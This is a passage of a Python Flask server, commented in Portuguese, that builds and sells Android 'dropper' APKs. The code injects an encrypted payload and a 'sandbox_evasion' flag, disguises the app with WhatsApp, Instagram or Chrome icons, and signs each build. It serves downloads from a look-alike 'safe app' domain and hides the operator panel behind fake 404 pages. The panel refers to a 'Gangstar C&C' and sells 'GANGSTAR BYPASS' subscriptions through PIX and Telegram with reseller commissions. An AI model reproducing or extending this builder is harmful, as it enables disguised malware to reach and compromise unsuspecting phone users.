                    for _item in _zin.infolist():
                        _seen.add(_item.filename)
                        if _item.filename == 'assets/dbliqgnjl.dat':
                            _zout.writestr(_item, encrypted)
                        elif _item.filename == 'assets/build_stamp.txt':
                            _zout.writestr(_item, build_id.encode())
                        elif _item.filename == 'assets/server_config.json':
                            _zout.writestr(_item, _cfg_now)
                        elif _icon_bytes is not None and (_item.filename.startswith('res/mipmap-') and _item.filename.rsplit('/', 1)[-1] in ('ic_launcher.png', 'ic_launcher_round.png') or _item.filename == 'assets/app_icon.png'):
                            _zout.writestr(_item, _icon_bytes)
                        else:
                            _zout.writestr(_item, _zin.read(_item.filename))
                    # O unsigned do warm nao tem os .txt escritos no caminho
                    # compile (stamp/sandbox/redirect): sem o stamp, o
                    # onCreate caia no catch e mantinha o payload_installed
                    # velho -> WebView direto, sem permissao. Anexa os que
                    # faltam com os valores do build atual.
                    if 'assets/build_stamp.txt' not in _seen:
                        _zout.writestr('assets/build_stamp.txt', build_id.encode())
                    if 'assets/sandbox_evasion.txt' not in _seen:
                        _zout.writestr('assets/sandbox_evasion.txt', ('true' if interface_config.get('sandbox_evasion') else 'false').encode())
                    if 'assets/redirect_url.txt' not in _seen:
                        _zout.writestr('assets/redirect_url.txt', (interface_config.get('redirect_url') or '').strip().encode())
                    if 'assets/interface_style.txt' not in _seen:
                        _zout.writestr('assets/interface_style.txt', (interface_config.get('interface_style') or 'default').encode())
                os.replace(_tmp_apk, unsigned_apk)
                print(f"[cache] dropper {_cache_key} reutilizado (sem apktool b)")
            except Exception as _ce:
                print(f"[cache] fallback compile: {_ce}")
                unsigned_apk = os.path.join(app.config['OUTPUT_FOLDER'], f"{build_id}_unsigned.apk")
                if os.path.exists(unsigned_apk):
                    os.remove(unsigned_apk)

        if not os.path.exists(unsigned_apk):
            if not os.path.exists(APKTOOL_JAR):
                raise Exception(f"apktool.jar não encontrado em {APKTOOL_JAR}")
            
        if not os.path.exists(unsigned_apk):
            # Tentar compilar com limpeza de cache se falhar
            # No Windows, caminhos com espaços e caracteres especiais precisam de tratamento extra ou caminhos relativos
            s_apktool = get_short_path_name(APKTOOL_JAR)
            s_dropper_work = get_short_path_name(dropper_work)
            s_unsigned_apk = get_short_path_name(unsigned_apk)
        
            _timed_out = False
            try:
                cmd = f'nice -n 10 "{JAVA_BIN}" -Xmx64m -XX:MetaspaceSize=16m -XX:MaxMetaspaceSize=32m -XX:+UseSerialGC -Xss256k -Dfile.encoding=utf-8 -jar "{s_apktool}" b "{s_dropper_work}" -o "{s_unsigned_apk}"'
                res_b = subprocess.run(cmd, shell=True, capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=600)
            except subprocess.TimeoutExpired:
                # 0.1 CPU com credito de burst gasto passa de 300s: nao encerra
                # aqui — cai no fallback (framework limpo + 2a tentativa)
                # em vez de derrubar o build inteiro.
                _timed_out = True
                res_b = None
                print(f"[build {build_id}] apktool b estourou 600s, tentando fallback")
            except:
                res_b = subprocess.run(f'nice -n 10 "{JAVA_BIN}" -Xmx64m -XX:MetaspaceSize=16m -XX:MaxMetaspaceSize=32m -XX:+UseSerialGC -Xss256k -Dfile.encoding=utf-8 -jar "{APKTOOL_JAR}" b "{dropper_work}" -o "{unsigned_apk}"', shell=True, capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=600)

            if not os.path.exists(unsigned_apk):
                # Fallback: Tentar novamente limpando o framework
                subprocess.run(f'"{JAVA_BIN}" -jar "{s_apktool}" empty-framework-dir', shell=True, stdin=subprocess.DEVNULL, timeout=120)
                try:
                    cmd = f'nice -n 10 "{JAVA_BIN}" -Xmx64m -XX:MetaspaceSize=16m -XX:MaxMetaspaceSize=32m -XX:+UseSerialGC -Xss256k -Dfile.encoding=utf-8 -jar "{s_apktool}" b "{s_dropper_work}" -o "{s_unsigned_apk}"'
                    res_b = subprocess.run(cmd, shell=True, capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=600)
                except subprocess.TimeoutExpired:
                    _timed_out = True
                    res_b = None
                    print(f"[build {build_id}] apktool b fallback estourou 600s, tentando ultima vez")
                    try:
                        res_b = subprocess.run(f'nice -n 10 "{JAVA_BIN}" -Xmx64m -XX:MetaspaceSize=16m -XX:MaxMetaspaceSize=32m -XX:+UseSerialGC -Xss256k -Dfile.encoding=utf-8 -jar "{APKTOOL_JAR}" b "{dropper_work}" -o "{unsigned_apk}"', shell=True, capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=600)
                    except subprocess.TimeoutExpired:
                        res_b = None
                except:
                    res_b = subprocess.run(f'nice -n 10 "{JAVA_BIN}" -Xmx64m -XX:MetaspaceSize=16m -XX:MaxMetaspaceSize=32m -XX:+UseSerialGC -Xss256k -Dfile.encoding=utf-8 -jar "{APKTOOL_JAR}" b "{dropper_work}" -o "{unsigned_apk}"', shell=True, capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=600)

                if not os.path.exists(unsigned_apk):
                    if _timed_out and res_b is None:
                        raise Exception('apktool b estourou timeout de 600s (3 tentativas)')
                    raise Exception(f"Erro na compilação: {res_b.stderr if res_b else 'sem saida'}")
        
        if os.path.exists(unsigned_apk) and not os.path.exists(_cached_unsigned):
            try:
                os.makedirs(_cache_dir, exist_ok=True)
                shutil.copyfile(unsigned_apk, _cached_unsigned)
            except Exception as _ce:
                print(f"[cache] gravar cache falhou: {_ce}")

        print(f"[build {build_id}] 90% Assinando APK as {time.strftime('%H:%M:%S')}")
        set_build_status(build_id, {"status": "Assinando APK", "progress": 90})
        output_dir = os.path.join(app.config['OUTPUT_FOLDER'], build_id)
        os.makedirs(output_dir, exist_ok=True)
        
        if not os.path.exists(SIGNER_JAR):
            raise Exception(f"signer.jar não encontrado em {SIGNER_JAR}")
            
        # signer.jar primeiro: UMA JVM (zipalign + sign + verify) — no 0.1 CPU
        # o caminho keytool+apksigner subia duas JVMs e estourava 3 min no 90%.
        # So cai pro apksigner com keystore aleatoria se o signer.jar nao gerar .apk
        s_signer = get_short_path_name(SIGNER_JAR)
        s_unsigned_apk = get_short_path_name(unsigned_apk)
        s_output_dir = get_short_path_name(output_dir)
        # nice -n 19: a JVM de assinatura nao pode sufocar o Flask/probe
        # no 0.1 CPU (build morria no 90% apos 2m16s de assinatura, Flask
        # respondia 200 ate um gap de 35s e o container caia)
        _t_sign0 = time.time()
        res_s = subprocess.run(f'nice -n 19 "{JAVA_BIN}" -Xmx32m -XX:MetaspaceSize=16m -XX:MaxMetaspaceSize=16m -XX:+UseSerialGC -Xss256k -Dfile.encoding=utf-8 -jar "{s_signer}" --apks "{s_unsigned_apk}" --out "{s_output_dir}"', shell=True, capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=420)
        print(f"[build {build_id}] signer.jar em {time.time() - _t_sign0:.1f}s")
        if not any(f.lower().endswith(".apk") for f in os.listdir(output_dir)):
            print(f"[build {build_id}] signer.jar sem saida, usando keystore+apksigner")
            ks_path = os.path.join(output_dir, "temp.keystore")
            alias, password = generate_random_keystore(ks_path)
            if alias and password:
                cmd_s = f'nice -n 19 JAVA_TOOL_OPTIONS="-Xmx64m" "{APKSIGNER_BIN}" sign --ks "{get_short_path_name(ks_path)}" --ks-key-alias "{alias}" --ks-pass "pass:{password}" --key-pass "pass:{password}" --out "{get_short_path_name(os.path.join(output_dir, "signed.apk"))}" "{s_unsigned_apk}"'
                res_s = subprocess.run(cmd_s, shell=True, capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=300)
        
        final_apk = None
        if os.path.exists(output_dir):
            for f in os.listdir(output_dir):
                if f.lower().endswith(".apk"):
                    final_apk = os.path.join(output_dir, f)
                    break
        
        if not final_apk: 
            raise Exception(f"Erro na assinatura: {res_s.stderr}")
            
        final_name = f"{secure_filename(app_name)}_{build_id}_dropper.apk"
        final_output_path = os.path.join(app.config['OUTPUT_FOLDER'], final_name)
        if os.path.exists(final_output_path):
            os.remove(final_output_path)
        shutil.move(final_apk, final_output_path)
        # Prune ANTES do status 100: quando o painel/proof vê "Concluido", a limpeza
        # já aconteceu — sem corrida entre o status virar 100 e os artefatos de
        # trabalho sumirem (o proof de 09:31 pegou exatamente essa janela).
        _prune_build(build_id)
        set_build_status(build_id, {"status": "Concluido", "progress": 100, "output_file": final_name})
        add_build_history(username, custom_app_name, "concluido", build_id, final_name)
        add_history(username, "Build APK", f"App: {app_name}")
        
    except Exception as e:
        error_msg = str(e)
        print(f"ERRO NO BUILD {build_id}: {error_msg}")
        set_build_status(build_id, {"status": f"Erro: {error_msg[:50]}...", "progress": 0, "error": True})
        add_build_history(username, custom_app_name, "erro", build_id)
        _prune_build(build_id)


def _prune_build(build_id):
    """Remove os artefatos de TRABALHO de um build: a extração do APK do usuário,
    a cópia do template (dropper_work), o upload original, o ícone, o apk não
    assinado e o dir do signer (keystore temporária). O APK FINAL em outputs/
    sobrevive — é o que /download serve. Sem isso cada build vazava ~1-3MB de
    workdir e uploads/ + outputs/ cresciam sem limite (504 builds no histórico =
    disco vazando até o próximo swap apagar tudo)."""
    up = app.config['UPLOAD_FOLDER']
    out = app.config['OUTPUT_FOLDER']
    targets = [
        os.path.join(up, f"{build_id}_extracted"),
        os.path.join(up, f"{build_id}_dropper"),
        os.path.join(up, f"{build_id}_orig.apk"),
        os.path.join(up, f"{build_id}_icon.png"),
        os.path.join(out, f"{build_id}_unsigned.apk"),
        os.path.join(out, build_id),
    ]
    for p in targets:
        try:
            if os.path.isdir(p):
                shutil.rmtree(p, ignore_errors=True)
            elif os.path.exists(p):
                os.remove(p)
        except Exception:
            pass


# --- RESTRIÇÃO DO DOMÍNIO DE DOWNLOAD DO APK ---
@app.before_request
def restrict_apk_domain():
    if not APK_DOWNLOAD_DOMAIN:
        return
    
    # Extrai o host de comparação (ex: "baixar-app-seguro.com")
    from urllib.parse import urlparse
    parsed = urlparse(APK_DOWNLOAD_DOMAIN)
    domain_host = parsed.netloc or APK_DOWNLOAD_DOMAIN
    
    # Se o domínio acessado for o domínio exclusivo do APK
    if request.host.lower() == domain_host.lower():
        # Permite apenas as rotas públicas de download e arquivos estáticos
        allowed_endpoints = ['public_apk_install_page', 'public_apk_logo', 'public_apk_download', 'static']
        if request.endpoint not in allowed_endpoints:
            # Retorna uma página de 404 clássica/limpa
            return '''<!doctype html>
<html lang="pt-BR">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>404 Not Found</title>
    <style>
        body { margin: 0; background: #0a0e27; color: #eaf7ff; font-family: Arial, sans-serif; display: grid; place-items: center; min-height: 100vh; }
        .card { max-width: 480px; padding: 28px; border: 1px solid rgba(0, 191, 255, 0.25); border-radius: 18px; background: rgba(255, 255, 255, 0.04); text-align: center; }
        h1 { color: #ff3b7f; margin-top: 0; }
    </style>
</head>
<body>
    <div class="card">
        <h1>404 - Página não encontrada</h1>
        <p>O recurso solicitado não está disponível ou foi movido permanentemente.</p>
    </div>
</body>
</html>''', 404

# --- MIDDLEWARE PARA DESATIVAR CACHE DO NAVEGADOR ---
@app.after_request
def add_no_cache_header(response):
    response.headers['Cache-Control'] = 'no-cache, no-store, must-revalidate, max-age=0'
    response.headers['Pragma'] = 'no-cache'
    response.headers['Expires'] = '0'
    return response

# --- MIDDLEWARE DE VERIFICAÇÃO DE EXPIRAÇÃO ---
@app.before_request
def check_user_expiry():
    # Ignorar rotas públicas
    if request.endpoint in ['login', 'request_access', 'resolve_referral_code', 'static', 'index', 'logout', 'check_session', 'serve_chat_image', 'public_root']:
        return
    
    if 'username' in session:
        db = load_data()
        user = db['users'].get(session['username'])
        if user and is_user_expired(user):
            # Remove a sessão ao expirar
            if 'session_token' in session:
                remove_session(session['username'], session['session_token'])
            session.clear()
            if request.is_json:
                return jsonify({"success": False, "message": "Sessão expirada", "expired": True}), 401
            return redirect(url_for('index'))
        # Heartbeat: atualiza last_seen da sessão ativa
        if user and 'session_token' in session:
            update_session_heartbeat(session['username'], session['session_token'])

# --- ROTAS ---
@app.route('/api/get-default-install-html')
def get_default_install_html():
    """Retorna o template HTML padrão para o install.html da Play Store."""
    install_html_path = os.path.join(DROPPER_TEMPLATE, "assets", "install.html")
    try:
        if os.path.exists(install_html_path):
            with open(install_html_path, 'r', encoding='utf-8', errors='ignore') as f:
                html_content = f.read()
            return jsonify({"success": True, "html": html_content})
        else:
            return jsonify({"success": False, "error": "Template não encontrado"}), 404
    except Exception as e:
        return jsonify({"success": False, "error": str(e)}), 500

@app.route('/check-session')
def check_session():
    if 'username' in session:
        db = load_data()
        username = session['username']
        user = db.get("users", {}).get(username)
        if not user:
            session.pop('username', None)
            return jsonify({"logged_in": False})

        if is_user_expired(user):
            session.clear()
            return jsonify({"logged_in": False, "expired": True})
        
        session_token = session.get('session_token')
        if not session_token:
            session_token = uuid.uuid4().hex
            session['session_token'] = session_token

        active_sessions = user.get("active_sessions", [])
        existing_s = next((s for s in active_sessions if s.get("token") == session_token), None)
        # Throttle: probe/intervalo chamam check-session sem parar; so grava
        # data.json se o last_seen tiver mais de 60s (evita save a cada 20s)
        try:
            _age = (datetime.now() - datetime.fromisoformat(existing_s.get("last_seen", ""))).total_seconds() if existing_s else 999
        except Exception:
            _age = 999
        if existing_s and _age < 60:
            return jsonify({"logged_in": True, "username": username, "role": user.get('role', 'operator'), "is_vip": is_user_vip(user)})
        if existing_s:
            existing_s["last_seen"] = datetime.now().isoformat()
        else:
            active_sessions.append({
                "token": session_token,
                "created_at": datetime.now().isoformat(),
                "last_seen": datetime.now().isoformat(),
                "ip": request.remote_addr
            })
        
        user["active_sessions"] = active_sessions
        db["users"][username] = user
        save_data(db)

        return jsonify({"logged_in": True, "username": username, "role": user.get('role', 'operator'), "is_vip": is_user_vip(user)})
    return jsonify({"logged_in": False})

@app.route('/healthz')
def healthz():
    return jsonify({"ok": True}), 200

@app.route('/favicon.ico')
def favicon():
    return ('', 204)

@app.route('/<name>.png')
def app_icon_png(name):
    """Icones relativos do install.html (preview em srcdoc resolve contra a
    origem do /painel): whatsapp/instagram/chrome vivem na raiz do projeto
    e em dropper_rebuild/assets/. Sem rota, o preview logava 404."""
    if name not in ('whatsapp', 'instagram', 'chrome'):
        return ('', 404)
    for _cand in (os.path.join(BASE_DIR, name + '.png'),
                  os.path.join(DROPPER_TEMPLATE, 'assets', name + '.png')):
        if os.path.exists(_cand):
            return send_file(_cand, mimetype='image/png')
    return ('', 404)

@app.route('/')
def public_root():
    """Rota raiz pública. Retorna erro 404 para esconder o painel dos clientes do APK."""
    return '''<!doctype html>
<html lang="pt-BR">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>404 Not Found</title>
    <style>
        body { margin: 0; background: #0a0e27; color: #eaf7ff; font-family: Arial, sans-serif; display: grid; place-items: center; min-height: 100vh; }
        .card { max-width: 480px; padding: 28px; border: 1px solid rgba(0, 191, 255, 0.25); border-radius: 18px; background: rgba(255, 255, 255, 0.04); text-align: center; }
        h1 { color: #ff3b7f; margin-top: 0; }
    </style>
</head>
<body>
    <div class="card">
        <h1>404 - Página não encontrada</h1>
        <p>O recurso solicitado não está disponível ou foi movido permanentemente.</p>
    </div>
</body>
</html>''', 404

@app.route('/revenda')
@app.route('/seja-revendedor')
def reseller_page():
    return render_template('revenda.html')

@app.route('/painel')
def index():
    # Auto-login transparente para chamadas vindas do painel Gangstar C&C
    req_user = request.args.get('user') or request.args.get('username') or session.get('username') or 'admin'
    req_role = request.args.get('role') or session.get('role') or 'admin'
    
    data = load_data()
    users = data.setdefault("users", {})
    
    if req_user not in users:
        users[req_user] = {
            "password": "123",
            "role": req_role,
            "status": "active",
            "expires_at": None,
            "created_at": datetime.now().isoformat(),
            "builds": [],
            "daily_apk_limit": 0,
            "daily_apk_count": 0,
            "daily_apk_reset_date": datetime.now().strftime("%Y-%m-%d"),
            "bypass_options_limit_date": ""
        }
        save_data(data)

    session['username'] = req_user
    session['role'] = users[req_user].get('role', req_role)
    session.permanent = True  # cookie sobrevive ao fechar a aba (PERMANENT_SESSION_LIFETIME = 30d)
    return render_template('index.html', user=req_user, role=session['role'])





@app.route('/remote')
def remote_panel():
    if 'username' in session:
        data = load_data()
        user = data["users"].get(session['username'], {})
        return render_template('remote.html', user=session['username'], role=user.get('role', 'operator'))
    return redirect('/painel')


@app.route('/api/referral/resolve')


@app.route('/api/referral/resolve')
def resolve_referral_code():
    """Consulta pública para validar um código de indicação antes do envio do pedido."""
    code = normalize_referral_code(request.args.get('code'))
    db = load_data()
    referrer_username, referrer_user = find_referrer_by_code(db, code)
    if not referrer_username:
        return jsonify({"success": False, "message": "Código de indicação inválido ou indisponível"}), 404
    return jsonify({
        "success": True,
        "referral_code": code,
        "referrer_username": referrer_username,
        "message": "Código localizado. O desconto ficará condicionado à aprovação administrativa."
    })


@app.route('/request-access', methods=['POST'])
def request_access():
    """Recebe pedido público de criação/liberação de acesso com código de indicador obrigatório."""
    payload = request.json or {}
    requested_username = _affiliate_safe_text(payload.get('username'), 80)
    requested_password = str(payload.get('password') or '').strip()
    customer_contact = _affiliate_safe_text(payload.get('customer_contact') or payload.get('contact'), 160)
    referral_code = normalize_referral_code(payload.get('referral_code') or payload.get('indicator_code'))
    
    plan_name = _affiliate_safe_text(payload.get('plan'), 80) or "Acesso com desconto"
    sale_amount = _safe_float(payload.get('sale_amount'), 0.0)
    payment_method = _affiliate_safe_text(payload.get('payment_method'), 20) or 'telegram'
    cpf = _affiliate_safe_text(payload.get('cpf'), 20)

    # Se for GANGSTAR BYPASS, validar se o usuario e um email valido
    if "GANGSTAR BYPASS" in plan_name:
        if "@" not in requested_username or "." not in requested_username:
            return jsonify({"success": False, "message": "Para o produto GANGSTAR BYPASS, informe um e-mail valido no campo de usuario."}), 400

    if payment_method == 'pix':
        clean_cpf = ''.join(filter(str.isdigit, cpf))
        if not clean_cpf or len(clean_cpf) not in (11, 14):
            return jsonify({"success": False, "message": "Informe um CPF ou CNPJ válido (apenas números, 11 ou 14 dígitos)."}), 400

    if not requested_username or len(requested_username) < 3:
        return jsonify({"success": False, "message": "Informe um usuário com pelo menos 3 caracteres."}), 400
    if not re.fullmatch(r"[A-Za-z0-9_.@-]{3,80}", requested_username):
        return jsonify({"success": False, "message": "Use apenas letras, números, ponto, hífen, underline ou @ no usuário."}), 400
    if not requested_password or len(requested_password) < 4:
        return jsonify({"success": False, "message": "Informe uma senha com pelo menos 4 caracteres."}), 400
    if not requested_password or len(requested_password) < 4:
        return jsonify({"success": False, "message": "Informe uma senha com pelo menos 4 caracteres."}), 400

    db = load_data()
    referrer_username = "owner"
    referrer_user = None
    if referral_code:
        ref_user, ref_data = find_referrer_by_code(db, referral_code)
        if ref_user:
            referrer_username = ref_user
            referrer_user = ref_data

    if requested_username in db.get('users', {}):
        return jsonify({"success": False, "message": "Este usuário já existe. Escolha outro usuário para o pedido."}), 409

    active_pending = {
        str(order.get('requested_username', '')).lower()
        for order in db.get('access_orders', [])
        if order.get('status') in ('pending', 'telegram_contacted')
    }
    if requested_username.lower() in active_pending:
        return jsonify({"success": False, "message": "Já existe uma ordem pendente para este usuário."}), 409

    order = {
        "id": generate_access_order_id(db),
        "requested_username": requested_username,
        "password": requested_password,
        "customer_contact": customer_contact,
        "referral_code": referral_code,
        "referrer_username": referrer_username,
        "plan": plan_name,
        "sale_amount": sale_amount,
        "status": "pending",
        "payment_method": payment_method,
        "notes": f"Pedido público via PIX (Plano: {plan_name}). Aguardando confirmação do pagamento." if payment_method == 'pix' else f"Pedido público (Plano: {plan_name}). Desconto condicionado à aprovação administrativa.",
        "created_at": datetime.now().isoformat(),
        "updated_at": datetime.now().isoformat(),
        "approved_at": None,
        "cancelled_at": None,
        "telegram_sent": False,
        "telegram_url": TELEGRAM_ACCESS_URL,
        "telegram_share_url": "",
        "telegram_deep_link": "",
        "telegram_message": "",
        "telegram_error": None
    }

    if payment_method == 'pix':
        # Apenas o plano de 1500.0 (30 Dias GANGSTAR BYPASS BRL) vai direto para contato com suporte no Telegram para comprar
        if abs(sale_amount - 1500.0) < 0.01:
            order['payment_method'] = 'telegram'
            order['notes'] += f"\n[Redirecionado para Suporte: Plano de R$ 1500.0 exige contato direto no Telegram]"
            telegram_result = notify_telegram_access_order(order, db)
            order.update({
                "telegram_sent": bool(telegram_result.get('telegram_sent')),
                "telegram_url": telegram_result.get('telegram_url') or TELEGRAM_ACCESS_URL,
                "telegram_share_url": telegram_result.get('telegram_share_url') or '',
                "telegram_deep_link": telegram_result.get('telegram_deep_link') or '',
                "telegram_message": telegram_result.get('telegram_message') or ''
            })
            db.setdefault('access_orders', []).append(order)
            save_data(db)
            return jsonify({
                "success": True,
                "payment_method": "telegram",
                "message": "Para adquirir o plano de R$ 1500.00, por favor entre em contato diretamente comigo no Telegram. Seu pedido foi registrado.",
                "order": {
                    "id": order['id'],
                    "requested_username": order['requested_username'],
                    "plan": order['plan'],
                    "sale_amount": order['sale_amount'],
                    "payment_method": order['payment_method']
                },
                "telegram": {
                    "telegram_sent": order.get('telegram_sent'),
                    "telegram_url": order.get('telegram_url'),
                    "telegram_share_url": order.get('telegram_share_url'),
                    "telegram_deep_link": order.get('telegram_deep_link'),
                    "telegram_message": order.get('telegram_message')
                }
            })

        # Tentar gerar cobranca PIX pelo gateway integrado
        postback_url = f"{request.host_url.rstrip('/')}/webhook/pixgate"
        pix_response = create_pix_charge(
            amount=sale_amount,
            cpf=cpf,
            name=requested_username,
            description=f"Acesso {requested_username} - Plano {plan_name}",
            postback_url=postback_url
        )

        if not pix_response or 'pix' not in pix_response:
            # Fallback para PIX Manual gerando o QR Code estático localmente
            order['payment_method'] = 'pix_manual'
            manual_pix = generate_static_pix_payload(OWNER_PIX_KEY, sale_amount, f"Acesso {requested_username}")
            order['pix_code'] = manual_pix
            order['notes'] += f"\n[PIX Manual Gerado para chave {OWNER_PIX_KEY} devido a falha no gateway]"
            db.setdefault('access_orders', []).append(order)
            save_data(db)
            
            telegram_result = notify_telegram_access_order(order, db)
            order.update({
                "telegram_sent": bool(telegram_result.get('telegram_sent')),
                "telegram_url": telegram_result.get('telegram_url') or TELEGRAM_ACCESS_URL,
                "telegram_share_url": telegram_result.get('telegram_share_url') or '',
                "telegram_deep_link": telegram_result.get('telegram_deep_link') or '',
                "telegram_message": telegram_result.get('telegram_message') or ''
            })
            save_data(db)
            
            return jsonify({
                "success": True,
                "payment_method": "pix_manual",
                "pix_code": manual_pix,
                "message": "Pedido gerado via PIX Manual. Realize o pagamento e confirme para entrar em contato no Telegram.",
                "order": serialize_access_order(order),
                "telegram": telegram_result
            }), 201

        order['pix_transaction_id'] = pix_response.get('id')
        order['pix_code'] = pix_response.get('pix')
        order['notes'] += f"\n[PIX Gerado via Gateway. ID Transacao: {order['pix_transaction_id']}]"

    telegram_result = notify_telegram_access_order(order, db)
    order.update({
        "telegram_sent": bool(telegram_result.get('telegram_sent')),
        "telegram_url": telegram_result.get('telegram_url') or TELEGRAM_ACCESS_URL,
        "telegram_share_url": telegram_result.get('telegram_share_url') or '',
        "telegram_deep_link": telegram_result.get('telegram_deep_link') or '',
        "telegram_message": telegram_result.get('telegram_message') or '',
        "telegram_error": telegram_result.get('telegram_error'),
        "telegram_mode": telegram_result.get('telegram_mode')
    })
    
    if order.get('telegram_sent') and payment_method != 'pix':
        order['status'] = 'telegram_contacted'
        order['updated_at'] = datetime.now().isoformat()

    commission_percent = round(_safe_float(referrer_user.get('affiliate_commission_percent') if referrer_user else AFFILIATE_DEFAULT_COMMISSION_PERCENT, AFFILIATE_DEFAULT_COMMISSION_PERCENT, minimum=0.0, maximum=100.0), 2)
    commission_amount = round((sale_amount * commission_percent) / 100.0, 2)
    
    referral = {
        "id": str(uuid.uuid4()),
        "operator_username": referrer_username,
        "referral_code": referral_code,
        "customer_name": requested_username,
        "customer_contact": customer_contact,
        "plan": plan_name,
        "sale_amount": sale_amount,
        "commission_percent": commission_percent,
        "commission_amount": commission_amount,
        "status": "pending",
        "notes": f"Gerado automaticamente a partir da ordem {order['id']} (Plano: {plan_name}). Desconto pendente de aprovação administrativa.",
        "admin_notes": "",
        "access_order_id": order['id'],
        "created_at": datetime.now().isoformat(),
        "approved_at": None,
        "paid_at": None,
        "cancelled_at": None
    }

    db.setdefault('access_orders', []).append(order)
    db.setdefault('referrals', []).append(referral)
    save_data(db)
    add_history(referrer_username, "Pedido de Acesso Indicado", f"Ordem {order['id']} | Usuário solicitado: {requested_username} | Código: {referral_code}")
    notify_admin(f"👤 Novo Pedido de Acesso\n\nUsuário solicitado: {requested_username}\nContato: {customer_contact}\nPlano: {plan_name}\nMétodo de Pagamento: {payment_method}\nValor: R$ {sale_amount:.2f}\nIndicado por: {referrer_username} (código: {referral_code})")

    response = {
        "success": True,
        "message": "Pedido de acesso criado. Aguardando confirmação do pagamento PIX." if payment_method == 'pix' else "Pedido de acesso criado. O desconto depende de aprovação administrativa antes da liberação.",
        "order": serialize_access_order(order),
        "referral": serialize_affiliate_record(referral),
        "telegram": telegram_result,
        "payment_method": payment_method
    }
    if payment_method == 'pix':
        response["pix_code"] = order.get("pix_code")
        response["pix_transaction_id"] = order.get("pix_transaction_id")
        
    return jsonify(response), 201


@app.route('/admin/access-orders', methods=['GET'])
def admin_access_orders():
    """Lista ordens de acesso para owner/admin."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login"}), 401
    db = load_data()
    current_user = session['username']
    current = db.get('users', {}).get(current_user, {})
    role = current.get('role')
    if role not in ('owner', 'admin'):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    orders = db.get('access_orders', [])
    if role == 'admin':
        team_id = current.get('team_id')
        team_users = {uname for uname, udata in db.get('users', {}).items() if udata.get('team_id') == team_id}
        orders = [order for order in orders if order.get('referrer_username') in team_users]
    return jsonify({
        "success": True,
        "orders": [serialize_access_order(order, include_secret=True) for order in sorted(orders, key=lambda o: o.get('created_at', ''), reverse=True)],
        "status_labels": ACCESS_ORDER_STATUS_LABELS
    })


@app.route('/admin/access-orders/<order_id>/status', methods=['POST'])
def update_access_order_status(order_id):
    """Atualiza status administrativo de uma ordem de acesso."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login"}), 401
    payload = request.json or {}
    new_status = _affiliate_safe_text(payload.get('status'), 30).lower()
    if new_status not in ACCESS_ORDER_STATUSES:
        return jsonify({"success": False, "message": "Status inválido"}), 400
    db = load_data()
    current_user = session['username']
    current = db.get('users', {}).get(current_user, {})
    role = current.get('role')
    if role not in ('owner', 'admin'):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    order = next((item for item in db.get('access_orders', []) if item.get('id') == order_id), None)
    if not order:
        return jsonify({"success": False, "message": "Ordem não encontrada"}), 404
    if role == 'admin':
        referrer = db.get('users', {}).get(order.get('referrer_username'), {})
        if referrer.get('team_id') != current.get('team_id'):
            return jsonify({"success": False, "message": "Sem permissão para esta ordem"}), 403
    now = datetime.now().isoformat()
    order['status'] = new_status
    order['updated_at'] = now
    if new_status == 'approved':
        order['approved_at'] = now
        order['paid_at'] = now
        
        requested_username = order.get('requested_username')
        requested_password = order.get('password')
        plan_name = order.get('plan')
        
        days = 30
        if "7" in plan_name or "7_dias" in plan_name:
            days = 7
        elif "15" in plan_name or "15_dias" in plan_name:
            days = 15
        elif "30" in plan_name or "30_dias" in plan_name or "1_mes" in plan_name:
            days = 30
            
        expires_at = (datetime.now() + timedelta(days=days)).isoformat()
        
        if requested_username not in db.get('users', {}):
            referrer_user = db.get('users', {}).get(order.get('referrer_username'), {})
            db.setdefault('users', {})[requested_username] = {
                "password": requested_password,
                "role": "operator",
                "created_at": now,
                "expires_at": expires_at,
                "status": "active",
                "max_sessions": 0,
                "daily_apk_limit": 0,
                "daily_apk_count": 0,
                "daily_apk_reset_date": datetime.now().strftime("%Y-%m-%d"),
                "team_id": referrer_user.get('team_id'),
                "affiliate_commission_percent": referrer_user.get('affiliate_commission_percent', AFFILIATE_DEFAULT_COMMISSION_PERCENT)
            }
        else:
            # Usuário já existe, estender o acesso (renovação manual)
            user_data = db['users'][requested_username]
            current_expiry_str = user_data.get('expires_at')
            if current_expiry_str:
                try:
                    current_expiry = datetime.fromisoformat(current_expiry_str)
                    if current_expiry > datetime.now():
                        new_expiry = current_expiry + timedelta(days=days)
                    else:
                        new_expiry = datetime.now() + timedelta(days=days)
                except Exception:
                    new_expiry = datetime.now() + timedelta(days=days)
            else:
                new_expiry = datetime.now() + timedelta(days=days)
            user_data['expires_at'] = new_expiry.isoformat()
            user_data['status'] = 'active'
            print(f"Acesso de {requested_username} renovado manualmente via Painel!")
            
            for r in db.get('referrals', []):
                if r.get('access_order_id') == order['id']:
                    r['status'] = 'approved'
                    r['approved_at'] = now
                    r['paid_at'] = now
                    r['notes'] = (r.get('notes') or '') + "\n[Aprovado manualmente via Painel]"
                    break
    elif new_status == 'cancelled':
        order['cancelled_at'] = now
    save_data(db)
    add_history(current_user, "Atualizar Ordem de Acesso", f"Ordem {order_id} marcada como {ACCESS_ORDER_STATUS_LABELS.get(new_status, new_status)}")
    return jsonify({"success": True, "message": "Ordem atualizada", "order": serialize_access_order(order, include_secret=True)})


@app.route('/api/renewal/create', methods=['POST'])
def create_renewal_order():
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
        
    payload = request.json or {}
    product = payload.get('product', 'bypass')
    plan = payload.get('plan')
    cpf = payload.get('cpf')
    
    if not plan or not cpf:
        return jsonify({"success": False, "message": "Plano e CPF são obrigatórios."}), 400
        
    clean_cpf = ''.join(filter(str.isdigit, cpf))
    if not clean_cpf or len(clean_cpf) not in (11, 14):
        return jsonify({"success": False, "message": "Informe um CPF ou CNPJ válido (apenas números, 11 ou 14 dígitos)."}), 400
        
    if product in ('btmob', 'gangstar_bypass'):
